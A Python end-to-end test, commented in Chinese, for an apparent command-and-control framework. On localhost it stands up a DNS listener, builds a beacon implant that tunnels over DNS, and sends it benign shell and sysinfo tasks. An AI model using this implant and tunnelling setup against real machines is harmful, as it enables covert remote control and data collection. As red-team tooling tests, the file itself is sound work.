"""DNS 隧道端到端测试。

服务端 DnsListener 监听 127.0.0.1:15353（非特权端口），
植入体把 127.0.0.1:15353 当作 resolver 直接查询。
"""
import os
import sys
import time
import subprocess

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "helpers"))

from yitian.common.config import Config
from yitian.server.core import TeamServer
from mkpayload import make_payload
from yitian.server.listeners import DnsListener

HERE = os.path.dirname(os.path.abspath(__file__))
RUN = os.path.join(HERE, "_run_dns")
os.makedirs(RUN, exist_ok=True)

DOMAIN = "cdn.yj.local"
DNS_PORT = 15353

cfg = Config(os.path.join(RUN, "s.json"))
cfg.data.update({
    "db_path": os.path.join(RUN, "t.db"),
    "loot_dir": os.path.join(RUN, "loot"),
    "dns_port": DNS_PORT,
    "dns_domain": DOMAIN,
    "debug": True,
})
cfg.save()

srv = TeamServer(cfg)
dl = DnsListener(srv, "127.0.0.1", DNS_PORT, DOMAIN)
dl.start()
time.sleep(0.3)
print("[*] DNS listener up 127.0.0.1:%d (%s)" % (DNS_PORT, DOMAIN))

res = make_payload(srv, {
    "name": "dns1",
    "host": "127.0.0.1",          # resolver 地址
    "port": DNS_PORT,
    "transport": "dns",
    "mode": "beacon",
    "sleep": 1,
    "jitter": 0,
    "dns_domain": DOMAIN,
    "resolver": "127.0.0.1",
    "resolver_port": DNS_PORT,
    "debug": True,
})
print("[*] payload: %s (%d bytes)" % (res["path"], res["size"]))

proc = subprocess.Popen([sys.executable, res["path"]],
                        stdout=subprocess.PIPE, stderr=subprocess.PIPE)

def wait_session(timeout=20):
    end = time.time() + timeout
    while time.time() < end:
        # 必须筛 alive。服务端启动时会把 DB 里上次运行留下的会话装回
        # registry（_restore_sessions），它们 hostname 一样、transport 一样，
        # 只是 alive=False。不筛的话第一次轮询就命中历史记录，任务发给
        # 死会话，两次 wait_task 各超时 25 秒，测试报 2 FAILURES。
        ss = [s for s in srv.registry.all()
              if s.transport == "dns" and s.alive]
        if ss and ss[0].hostname:
            return ss[0]
        time.sleep(0.3)
    return None

def wait_task(tid, timeout=25):
    end = time.time() + timeout
    while time.time() < end:
        t = srv.store.get_task(tid)
        if t and t.get("status") in (2, 3):
            return t
        time.sleep(0.3)
    return srv.store.get_task(tid)

fail = 0
try:
    sess = wait_session()
    if not sess:
        print("[!] DNS 上线失败")
        out, err = proc.communicate(timeout=3)
        print("stdout:", out.decode("utf-8", "replace")[:2000])
        print("stderr:", err.decode("utf-8", "replace")[:2000])
        raise SystemExit(1)
    print("[+] DNS 上线: %s %s@%s" % (sess.id, sess.username, sess.hostname))

    # 1) shell
    tid = srv.task(sess.id, "shell", {"cmd": "echo DNS_TUNNEL_OK"})
    t = wait_task(tid)
    out = (t.get("output") or b"")
    if isinstance(out, str):
        out = out.encode()
    txt = out.decode("utf-8", "replace").strip()
    print("[1] DNS shell: %r" % txt)
    if "DNS_TUNNEL_OK" not in txt:
        fail += 1

    # 2) sysinfo
    tid = srv.task(sess.id, "sysinfo", {})
    t = wait_task(tid)
    out = t.get("output") or b""
    if isinstance(out, str):
        out = out.encode()
    txt = out.decode("utf-8", "replace")
    print("[2] DNS sysinfo 长度: %d" % len(txt))
    if "hostname" not in txt:
        fail += 1

finally:
    try:
        proc.kill()
    except Exception:
        pass
    dl.stop()

print()
print("RESULT:", "ALL PASS" if fail == 0 else "%d FAILURES" % fail)
sys.exit(1 if fail else 0)
